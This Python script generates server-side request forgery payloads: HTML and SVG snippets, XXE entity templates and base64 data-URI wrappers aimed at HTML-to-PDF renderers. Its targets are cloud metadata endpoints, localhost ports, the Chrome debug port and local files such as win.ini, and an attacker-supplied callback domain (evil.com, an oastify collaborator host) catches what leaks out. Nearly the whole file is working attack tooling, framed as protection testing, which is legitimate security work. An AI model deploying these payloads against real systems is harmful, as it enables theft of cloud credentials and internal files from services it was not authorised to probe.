#!/usr/bin/env python3
"""
ssrf_payload_generator.py

Generate HTML/SVG snippets that probe various URL schemes and local files,
useful for testing SSRF protections in HTML-to-PDF pipelines or other renderers.

Usage:
    python ssrf_payload_generator.py [--domain evil.com]
                                     [--os win linux]
                                     [--escape-quotes]
                                     [--output payloads.html]

Options:
    --domain         Base domain for remote payloads (default: 127.0.0.1)
    --os             Which OS local-file probes to include (choices: win, linux;
                     default: both)
    --escape-quotes  Escape all double quotes in the output (\" → \\\" )
    --output         Write payloads to this file instead of stdout
"""

import argparse
import sys
import base64
from pathlib import Path
from typing import List, Dict

# ──────────────────────────────────────────────────────────────
# Configuration: default schemes, templates, and local files
# ──────────────────────────────────────────────────────────────

DEFAULT_SCHEMES = [
    "dict","dns","file","ftp","ftps","gopher","gophers","http","https","imap","imaps","jar","ldap","ldaps","mqtt","nfs","pop3","pop3s","rtmp","rtmpe","rtmps","rtmpt","rtmpte","rtmpts","rtsp","scp","sftp","sip","smb","smbs","smtp","smtps","ssh","tcp","telnet","tftp","udp","ws","wss",
]

TEMPLATES: Dict[str, str] = {
    # Core fetchers
    "img":        '<img src="{u}">',
    "imgonerror": '<img src="x" onerror="document.write("<iframe src="{u}"></iframe>")">',
    "imgset":     '<img srcset="{u} 1x">',
    "script":     '<script src="{u}"></script>',
    "script2":    '<script>  x = new XMLHttpRequest;  x.onload = function() {{      document.write(this.responseText)  }};  x.open("GET", "{u}");  x.send();</script>',
    "iframe":     '<iframe src="{u}"></iframe>',
    "iframe2":    '<iframe srcdoc="{u}"></iframe>',
    "embed":      '<embed src="{u}">',
    "object":     '<object data="{u}"></object>',
    "link":      '<link rel="attachment" href="{u}">',
    "audio":      '<audio src="{u}"></audio>',
    "video":      '<video src="{u}" poster="{u}"></video>',
    "source":     '<source src="{u}">',
    "track":      '<track src="{u}">',
    "portal":     '<portal src="{u}" id=portal></portal>',
    # Navigation & forms
    "a":          '<a href="{u}">link</a>',
    "area":       '<area href="{u}" shape="rect" coords="0,0,50,50">',
    "form":       '<form action="{u}"></form>',
    "input":      '<input type="image" src="{u}">',
    "meta":       '<meta http-equiv="refresh" content="0;url={u}">',
    "base":       '<base href="{u}">',
    # CSS-driven
    "div":        '<div style="background-image:url(\'{u}\')"></div>',
    "style":      '<style>@import "{u}";</style>',
    "style2":     '<span style="display:inline-block; width:50px; height:50px; background-image: url("{u}"); background-size: cover;"></span>',
    "body":       '<body background="{u}">',
    # SVG elements
    "svgimg":    '<svg><image href="{u}"/></svg>',
    "svguse":    '<svg><use href="{u}#icon"/></svg>',
    "svgfilter": '<svg><filter><feImage href="{u}"/></filter></svg>',
    "svgxss":    '<?xml version="1.0" standalone="no"?><!DOCTYPE svg PUBLIC "-//W3C//DTD SVG 1.1//DTD/svg11.dtd"  "http://www.w3.org/Graphics/SVG/1.1/DTD/svg11.dtd"><svg version="1.1" baseProfile="full" xmlns="http://www.w3.org/2000/svg">  <polygon id="triangle" points="0,0 0,50 50,0" fill="#009900" stroke="#004400"/>  <script type="text/javascript">    fetch("{u}").catch(()=>{{}});  </script></svg>',
    "svgxssecho":'<?xml version="1.0" standalone="no"?><!DOCTYPE svg PUBLIC "-//W3C//DTD SVG 1.1//DTD/svg11.dtd"  "http://www.w3.org/Graphics/SVG/1.1/DTD/svg11.dtd"><svg version="1.1" baseProfile="full" xmlns="http://www.w3.org/2000/svg">  <polygon id="triangle" points="0,0 0,50 50,0" fill="#009900" stroke="#004400"/> <script type="text/javascript">fetch("{u}")  .then(response => response.text())  .then(svgContent => {{    document.write(svgContent);  }})  .catch(error => {{    console.error("Error loading SVG:", error);    document.write("Failed to load SVG.");  }});</script>',
    "svgssrf":    '<?xml version="1.0" standalone="no"?><svg xmlns:svg="http://www.w3.org/2000/svg" xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" width="200" height="200"><image height="30" width="30" xlink:href="{u}" /></svg>',
    "svgxxe":     '<?xml version="1.0" standalone="yes"?><!DOCTYPE test [ <!ENTITY xxe SYSTEM "{u}" > ]><svg width="128px" height="128px" xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" version="1.1"><text font-size="16" x="0" y="16">&xxe;</text></svg>',
    "svgxxe2":    '<!DOCTYPE svg [<!ELEMENT svg ANY ><!ENTITY % sp SYSTEM "{u}">%sp;%param1;]><svg viewBox="0 0 200 200" version="1.2" xmlns="http://www.w3.org/2000/svg" style="fill:red">      <text x="15" y="100" style="fill:black">XXE via SVG</text>      <rect x="0" y="0" rx="10" ry="10" width="200" height="200" style="fill:pink;opacity:0.7"/>      <flowRoot font-size="15">         <flowRegion>           <rect x="0" y="0" width="200" height="200" style="fill:red;opacity:0.3"/>         </flowRegion>         <flowDiv>            <flowPara>&exfil;</flowPara>         </flowDiv>      </flowRoot></svg>',
    # Legacy
    "applet":     '<applet code="X.class" codebase="{u}"></applet>',
    "param":      '<object><param name="movie" value="{u}"></object>',
    # mPDF
    "annont":     '<annotation file="{u}" content="{u}" icon="Graph" title="Attached File" pos-x="195" />',
}

WINDOWS_LOCAL_FILES = [
    r"C:\Windows\win.ini",
    r"C:\\Windows\\win.ini",
    r"C:/Windows/win.ini",
    r"C:\Program Files\Internet Explorer\images\bing.ico",
    r"C:\\Program Files\\Internet Explorer\\images\\bing.ico",
    r"C:/Program Files/Internet Explorer/images/bing.ico",
]

LINUX_LOCAL_FILES = [
    "/etc/hostname",
]

STATIC_HOSTS = [
    "127.0.0.1:80",
    "127.0.0.1:3000",
    "127.0.0.1:5000",
    "127.0.0.1:8000",
    "127.0.0.1:8080",
    "169.254.169.254",
    "169.254.169.254/metadata/health", # Azure metadata without "Metadata: true" header
    "localhost:40342/metadata/instance?api-version=2020-06-01", # Azure ARC
    "localhost:9222/json/list", # chrome dev port
    "instance-data",
    "metadata.google.internal",
    "100.100.100.200",
    "192.0.0.192",
]


# ──────────────────────────────────────────────────────────────
# Payload generation logic
# ──────────────────────────────────────────────────────────────

def build_remote_payloads(domains: List[str],
                          schemes: List[str],
                          templates: Dict[str, str]) -> List[str]:
    payloads = []
    for host in STATIC_HOSTS:
        uri = f"http://{host}"
        # include every template for each static host
        for key, tpl in templates.items():
            payloads.append(tpl.format(u=uri))
    for domain in domains:
        if domain.startswith(("http://", "https://")) or domain.startswith("/"):
            # absolute URL or path, use directly
            for tpl in templates.values():
                payloads.append(tpl.format(u=domain))
        else:
            for key, tpl in templates.items():
                for scheme in schemes:
                    host = f"{scheme}-{key}.{domain}"
                    uri = f"{scheme}://{host}"
                    payloads.append(tpl.format(u=uri))
    return payloads


def build_local_payloads(files: List[str],
                         templates: Dict[str, str]) -> List[str]:
    payloads = []
    for path in files:
        for handle in ['file://','file://127.0.0.1']:
            uri = f"{handle}{path}"
            for tpl in templates.values():
                payloads.append(tpl.format(u=uri))
    return payloads

def build_data_uri_payloads(domains: List[str],
                            schemes: List[str],
                            templates: Dict[str, str]) -> List[str]:
    """
    For the special 'svg-xss' template, substitute {u} for each scheme://host,
    base64-encode the entire SVG, and wrap in iframe/embed/object tags.
    """
    payloads = []
    for domain in domains:
        if domain.startswith(("http://", "https://")) or domain.startswith("/"):
            # absolute URL or path, use directly
            for tpl in templates.values():
                payloads.append(tpl.format(u=domain))
        else:
            for key in ("svgxss", "svgxssecho", "svgssrf", "svgxxe", "svgxxe2"):
                raw_tpl = templates[key]
                for scheme in schemes:
                    host = f"{scheme}-{key}.{domain}"
                    uri = f"{scheme}://{host}"
                    filled = raw_tpl.format(u=uri)
                    b64 = base64.b64encode(filled.encode("utf-8")).decode("ascii")
                    data_uri = f"data:image/svg+xml;base64,{b64}"
                    payloads.extend([
                        f'<iframe src="{data_uri}"></iframe>',
                        f'<embed src="{data_uri}">',
                        f'<object data="{data_uri}"></object>',
                        f'<img src="{data_uri}"></img>',
                    ])
    return payloads

# ──────────────────────────────────────────────────────────────
# CLI and main
# ──────────────────────────────────────────────────────────────

def parse_args():
    parser = argparse.ArgumentParser(description="SSRF Payload Generator")
    parser.add_argument(
        "--domain", "-d",
        nargs="+",
        default=["127.0.0.1"],
        help="One or more domains or absolute URLs for remote payloads (e.g. <collab>.oastify.com example.com /favicon.ico)"
    )
    parser.add_argument(
        "--os", "-s",
        nargs='+',
        choices=["win", "linux"],
        default=["win", "linux"],
        help="Which OS local-file probes to include (default: both)"
    )
    parser.add_argument(
        "--escape-quotes", "-e",
        action="store_true",
        help="Escape all double quotes in the output (\" → \\\" )"
    )
    parser.add_argument(
        "--output", "-o",
        help="Write payloads to this file instead of stdout"
    )
    return parser.parse_args()


def main():
    args = parse_args()

    # remote payloads
    remote = build_remote_payloads(args.domain, DEFAULT_SCHEMES, TEMPLATES)

    # select local files based on --os
    local_files = []
    if "win" in args.os:
        local_files.extend(WINDOWS_LOCAL_FILES)
    if "linux" in args.os:
        local_files.extend(LINUX_LOCAL_FILES)
    local = build_local_payloads(local_files, TEMPLATES)

    data_uri = build_data_uri_payloads(args.domain, DEFAULT_SCHEMES, TEMPLATES)

    all_payloads = remote + local + data_uri

    # optional quote-escaping
    if args.escape_quotes:
        all_payloads = [p.replace('"', r'\"') for p in all_payloads]

    # output
    if args.output:
        out_path = Path(args.output)
        out_path.write_text("\n".join(all_payloads))
        print(f"[+] Payloads written to {out_path.resolve()}", file=sys.stderr)
    else:
        for line in all_payloads:
            print(line)


if __name__ == "__main__":
    main()

